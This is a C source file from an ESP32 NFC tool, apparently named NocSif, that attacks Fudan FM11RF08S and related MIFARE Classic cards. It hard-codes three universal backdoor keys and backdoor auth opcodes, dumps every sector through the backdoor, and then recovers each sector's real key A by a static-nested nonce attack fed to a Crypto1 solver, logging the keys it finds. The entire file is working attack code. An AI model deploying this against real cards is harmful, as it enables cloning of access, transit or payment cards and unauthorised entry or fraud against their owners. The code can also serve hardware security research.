/*
 * NocSif — Fudan FM11RF08S / FM11RF08 backdoor-auth dump + static-nested key recovery.
 * See nfc_fm11rf08s.h for the device-class framing + constant provenance.
 *
 * NO CRYPTO1 cipher math here — the solver (nocsif_nested_solve in mfkey32.c) is reused
 * verbatim. The RF side is driven through the extern "C" shims in nfc.cpp.
 */
#include "nfc_fm11rf08s.h"
#include "mfkey32.h"

#include <string.h>
#include <stdio.h>

#include "esp_log.h"
#include "esp_timer.h"

static const char *TAG = "fm11";

/* ---- published backdoor opcodes (Flipper Momentum mf_classic.h) -------------------------- */
#define FM11_CMD_BACKDOOR_AUTH_KEY_A  0x64U
#define FM11_CMD_BACKDOOR_AUTH_KEY_B  0x65U
/* standard MIFARE Classic auth opcodes — used for the ENCRYPTED nested auth to the target */
#define FM11_CMD_AUTH_KEY_A           0x60U
#define FM11_CMD_AUTH_KEY_B           0x61U

#define FM11_BLOCK_LEN                16U

/* nfc.cpp's nfc_key_stage() slot indices (mirrored here to avoid pulling nfc.h / rfal.h). */
#define FM11_KEY_SLOT_A 0U
#define FM11_KEY_SLOT_B 1U

/* ---- published Fudan universal backdoor keys (Flipper Momentum mf_classic_poller.c) ------
 *
 * Order matters: Auth3 (the FM11RF08S-specific key) is tried first, since this is the chip
 * class the task targets and the only one with the static-encrypted-nonce quirk that makes
 * on-watch key recovery feasible with the existing solver. Auth1 and Auth2 open the other
 * Fudan variants for the backdoor DUMP (no real-key recovery here — classic nested handles
 * those via the existing nocsif_nfc_request_nested_recover path). */
static const uint8_t k_fm11_backdoor_keys[3][6] = {
    { 0xA3, 0x96, 0xEF, 0xA4, 0xE2, 0x4F }, /* Auth3 — FM11RF08S (static encrypted nonce)   */
    { 0xA3, 0x16, 0x67, 0xA8, 0xCE, 0xC1 }, /* Auth1 — Fudan / Infineon / NXP                */
    { 0x51, 0x8B, 0x33, 0x54, 0xE7, 0x60 }, /* Auth2 — Fudan (sometimes static)              */
};
static const nocsif_fm11_backdoor_t k_fm11_backdoor_ids[3] = {
    NOCSIF_FM11_AUTH3,
    NOCSIF_FM11_AUTH1,
    NOCSIF_FM11_AUTH2,
};
#define FM11_N_BACKDOOR_KEYS  3

/* Trial block for the detect pass: block 0 is sector 0's first block on EVERY MIFARE Classic
 * geometry (1K / 4K / Mini), so this probe is universally valid before the chip is sized. */
#define FM11_TRIAL_BLOCK 0U

/* ---- geometry (MIFARE Classic layout; matches RfalMf1Class::sectorFirstBlock) ------------ */

static uint8_t fm11_sector_first_block(uint8_t sec) {
    return (sec < 32U) ? (uint8_t)(sec * 4U) : (uint8_t)(128U + (sec - 32U) * 16U);
}
static uint8_t fm11_sector_block_count(uint8_t sec) {
    return (sec < 32U) ? 4U : 16U;
}

/* Progress-bridge: nocsif_nested_solve expects (void *ctx, int permille); our RF yield takes
 * no args. Bridging keeps mfkey32.h unchanged. */
static void fm11_progress_cb(void *ctx, int permille) {
    (void)ctx; (void)permille;
    nocsif_nfc_fm11_rf_yield();
}

/* ---- Phase 1: detect — trial the 3 backdoor keys with opcode 0x64 ------------------------ */

static int fm11_detect(uint8_t key_out[6])
{
    for (int i = 0; i < FM11_N_BACKDOOR_KEYS; i++) {
        nocsif_fm11_cstate_t st;
        if (nocsif_nfc_fm11_rf_backdoor_auth(FM11_TRIAL_BLOCK, FM11_CMD_BACKDOOR_AUTH_KEY_A,
                                             k_fm11_backdoor_keys[i], &st)) {
            memcpy(key_out, k_fm11_backdoor_keys[i], 6);
            return (int)k_fm11_backdoor_ids[i];
        }
        nocsif_nfc_fm11_rf_yield();
    }
    return NOCSIF_FM11_NONE;
}

/* ---- Phase 2: dump — open every sector via the backdoor, read every block ---------------- */

static int fm11_dump_backdoor(const uint8_t backdoor_key[6], uint8_t sectors_total,
                              uint16_t *blocks_read_out)
{
    int sectors_ok = 0;
    uint16_t blocks_read = 0;
    for (uint8_t sec = 0; sec < sectors_total; sec++) {
        uint8_t first = fm11_sector_first_block(sec);
        uint8_t cnt   = fm11_sector_block_count(sec);
        nocsif_fm11_cstate_t st;
        if (!nocsif_nfc_fm11_rf_backdoor_auth(first, FM11_CMD_BACKDOOR_AUTH_KEY_A,
                                              backdoor_key, &st)) {
            continue;                               /* sector not responding — carry on         */
        }
        sectors_ok++;
        for (uint8_t b = 0; b < cnt; b++) {
            uint8_t blk = (uint8_t)(first + b);
            uint8_t data[FM11_BLOCK_LEN];
            if (nocsif_nfc_fm11_rf_read_block(&st, blk, data)) {
                nocsif_nfc_fm11_rf_stage_block(blk, data, FM11_BLOCK_LEN);
                blocks_read++;
            }
        }
        nocsif_nfc_fm11_rf_yield();
    }
    if (blocks_read_out != NULL) { *blocks_read_out = blocks_read; }
    return sectors_ok;
}

/* ---- Phase 3: recover — static-nested with the backdoor as the calibration oracle ---------
 *
 * Per Flipper Momentum lib/nfc/protocols/mf_classic/mf_classic_poller.c (nested calibrate /
 * collect handlers), the FM11RF08S attack has two phases per TARGET block:
 *
 *   CALIBRATE  anchor_backdoor_auth(key=backdoor) + nested_backdoor_auth(target_block) ->
 *              decrypt nt_enc with the backdoor key -> PLAINTEXT static nonce for the block.
 *   COLLECT    anchor_backdoor_auth(key=backdoor) + nested_NORMAL_auth(target_block, 0x60) ->
 *              observe nt_enc encrypted under the TARGET sector's REAL key.
 *
 * Feeding (plaintext, nt_enc, parity) pairs from TWO DIFFERENT blocks within the same sector
 * gives the existing nocsif_nested_solve two distinct plaintext nonces encrypted by the same
 * target key — the condition mfkey32.c's static path documents as "the card's two static
 * values" that intersect to the unique 48-bit key. */

typedef struct {
    bool     have_plain[4];
    uint32_t nt_plain[4];           /* plaintext static nonce per block_in_sector (0..3)   */
    bool     have_enc[4];
    uint32_t nt_enc[4];             /* encrypted nonce under the TARGET's real key         */
    uint8_t  par[4][4];             /* raw parity bits of the encrypted nonce               */
} fm11_nonce_bundle_t;

static void fm11_calibrate_block(const uint8_t backdoor_key[6], uint32_t uid,
                                 uint8_t anchor_block, uint8_t target_block,
                                 fm11_nonce_bundle_t *bundle, int idx)
{
    nocsif_fm11_cstate_t st;
    if (!nocsif_nfc_fm11_rf_backdoor_auth(anchor_block, FM11_CMD_BACKDOOR_AUTH_KEY_A,
                                          backdoor_key, &st)) {
        return;
    }
    uint32_t nt_enc = 0;
    uint8_t  par[4] = {0};
    /* Nested with the BACKDOOR opcode so the card encrypts nt under the backdoor key again;
     * we can then decrypt it to get the PLAINTEXT static nonce for this block. */
    if (!nocsif_nfc_fm11_rf_nested_auth(&st, target_block, FM11_CMD_BACKDOOR_AUTH_KEY_A,
                                        &nt_enc, par)) {
        return;
    }
    uint32_t nt_plain = 0;
    if (!nocsif_nfc_fm11_rf_decode_nt(backdoor_key, uid, nt_enc, &nt_plain)) {
        return;
    }
    bundle->nt_plain[idx]   = nt_plain;
    bundle->have_plain[idx] = true;
}

static void fm11_collect_block(const uint8_t backdoor_key[6], uint8_t anchor_block,
                               uint8_t target_block, uint8_t target_auth_cmd,
                               fm11_nonce_bundle_t *bundle, int idx)
{
    nocsif_fm11_cstate_t st;
    if (!nocsif_nfc_fm11_rf_backdoor_auth(anchor_block, FM11_CMD_BACKDOOR_AUTH_KEY_A,
                                          backdoor_key, &st)) {
        return;
    }
    uint32_t nt_enc = 0;
    uint8_t  par[4] = {0};
    if (!nocsif_nfc_fm11_rf_nested_auth(&st, target_block, target_auth_cmd, &nt_enc, par)) {
        return;
    }
    bundle->nt_enc[idx]   = nt_enc;
    memcpy(bundle->par[idx], par, 4);
    bundle->have_enc[idx] = true;
}

static bool fm11_recover_sector_key(const uint8_t backdoor_key[6], uint32_t uid,
                                    uint8_t sector, uint8_t target_auth_cmd,
                                    uint8_t anchor_block, uint8_t key_out[6])
{
    fm11_nonce_bundle_t bundle;
    memset(&bundle, 0, sizeof bundle);
    uint8_t first = fm11_sector_first_block(sector);
    uint8_t cnt   = fm11_sector_block_count(sector);
    if (cnt > 4U) { cnt = 4U; }                 /* 4K sectors: first 4 blocks suffice here */

    for (uint8_t b = 0; b < cnt; b++) {
        fm11_calibrate_block(backdoor_key, uid, anchor_block, (uint8_t)(first + b),
                             &bundle, (int)b);
        nocsif_nfc_fm11_rf_yield();
        fm11_collect_block(backdoor_key, anchor_block, (uint8_t)(first + b),
                           target_auth_cmd, &bundle, (int)b);
        nocsif_nfc_fm11_rf_yield();
    }

    nocsif_nested_nonce_t nn[NOCSIF_NESTED_MAX_NONCES];
    int n = 0;
    for (uint8_t b = 0; b < cnt && n < NOCSIF_NESTED_MAX_NONCES; b++) {
        if (!bundle.have_plain[b] || !bundle.have_enc[b]) { continue; }
        bool dup = false;
        for (int j = 0; j < n; j++) {
            if (nn[j].nt == bundle.nt_plain[b]) { dup = true; break; }
        }
        if (dup) { continue; }                  /* static plaintext — drop duplicates         */
        nn[n].nt     = bundle.nt_plain[b];
        nn[n].nt_enc = bundle.nt_enc[b];
        memcpy(nn[n].par, bundle.par[b], 4);
        n++;
    }
    if (n < NOCSIF_NESTED_MIN_NONCES) { return false; }

    nocsif_mfkey_result_t r = nocsif_nested_solve(uid, nn, n, key_out,
                                                  fm11_progress_cb, NULL);
    return (r == NOCSIF_MFKEY_OK);
}

/* ---- Entrypoint -------------------------------------------------------------------------- */

nocsif_fm11_backdoor_t nocsif_nfc_fm11_run(uint32_t uid32, uint32_t mem_bytes,
                                           nocsif_fm11_result_t *out)
{
    nocsif_fm11_result_t local;
    memset(&local, 0, sizeof local);

    int64_t t0 = esp_timer_get_time();

    uint8_t backdoor_key[6];
    int b = fm11_detect(backdoor_key);
    if (b == NOCSIF_FM11_NONE) {
        snprintf(local.verdict, sizeof local.verdict,
                 "FM11: no Fudan backdoor accepted \xC2\xB7 falls back to dictionary dump.");
        local.elapsed_ms = (uint32_t)((esp_timer_get_time() - t0) / 1000);
        if (out != NULL) { *out = local; }
        return NOCSIF_FM11_NONE;
    }
    local.backdoor = (nocsif_fm11_backdoor_t)b;
    memcpy(local.key, backdoor_key, 6);

    uint8_t sectors_total = (mem_bytes >= 4096U) ? 40U : (mem_bytes <= 320U) ? 5U : 16U;
    local.sectors_total = sectors_total;

    ESP_LOGW(TAG, "==== FM11RF08S backdoor flow ====  UID32=%08X, %u sectors, class %d "
                  "(key %02X%02X%02X%02X%02X%02X)",
             (unsigned)uid32, sectors_total, b,
             backdoor_key[0], backdoor_key[1], backdoor_key[2],
             backdoor_key[3], backdoor_key[4], backdoor_key[5]);

    /* Phase 2 — full dump via the universal backdoor key. */
    uint16_t blocks = 0;
    int dumped = fm11_dump_backdoor(backdoor_key, sectors_total, &blocks);
    local.sectors_dumped = (uint8_t)dumped;
    local.blocks_read    = blocks;
    ESP_LOGW(TAG, "  phase 2 backdoor dump: %d/%u sectors, %u blocks",
             dumped, sectors_total, blocks);

    /* Phase 3 — attempt real-key recovery per sector, Auth3 (FM11RF08S) only. The other
     * backdoor classes (Auth1 / Auth2) do not generally have the static-encrypted-nonce
     * quirk; their real keys fall to normal weak-nested, which the existing
     * nocsif_nfc_request_nested_recover path handles — not this file's business. */
    int recovered = 0;
    if (local.backdoor == NOCSIF_FM11_AUTH3) {
        /* Anchor sector 0, except when sector 0 is itself the target (use sector 1 then,
         * so the nested auth does not degenerate into re-authing the same session block). */
        uint8_t anchor_sec0_first = fm11_sector_first_block(0);
        uint8_t anchor_sec1_first = fm11_sector_first_block(1);
        for (uint8_t sec = 0; sec < sectors_total; sec++) {
            uint8_t anchor_block = (sec == 0U) ? anchor_sec1_first : anchor_sec0_first;
            uint8_t key_a[6] = {0};
            if (fm11_recover_sector_key(backdoor_key, uid32, sec, FM11_CMD_AUTH_KEY_A,
                                        anchor_block, key_a)) {
                recovered++;
                nocsif_nfc_fm11_rf_stage_key(sec, FM11_KEY_SLOT_A, key_a);
                ESP_LOGW(TAG, "  sector %2u: RECOVERED key A = %02X%02X%02X%02X%02X%02X",
                         sec, key_a[0], key_a[1], key_a[2],
                         key_a[3], key_a[4], key_a[5]);
            }
            nocsif_nfc_fm11_rf_yield();
        }
    }
    local.sectors_recovered = (uint8_t)recovered;
    local.elapsed_ms        = (uint32_t)((esp_timer_get_time() - t0) / 1000);

    if (local.backdoor == NOCSIF_FM11_AUTH3) {
        snprintf(local.verdict, sizeof local.verdict,
                 "FM11RF08S \xC2\xB7 dumped %u/%u sectors (%u blocks) \xC2\xB7 recovered %d real key%s.",
                 local.sectors_dumped, sectors_total, blocks,
                 recovered, recovered == 1 ? "" : "s");
    } else {
        snprintf(local.verdict, sizeof local.verdict,
                 "Fudan clone (class %d) \xC2\xB7 dumped %u/%u sectors (%u blocks).",
                 (int)local.backdoor, local.sectors_dumped, sectors_total, blocks);
    }
    ESP_LOGW(TAG, "  verdict: %s", local.verdict);
    ESP_LOGW(TAG, "========================================");

    if (out != NULL) { *out = local; }
    return local.backdoor;
}
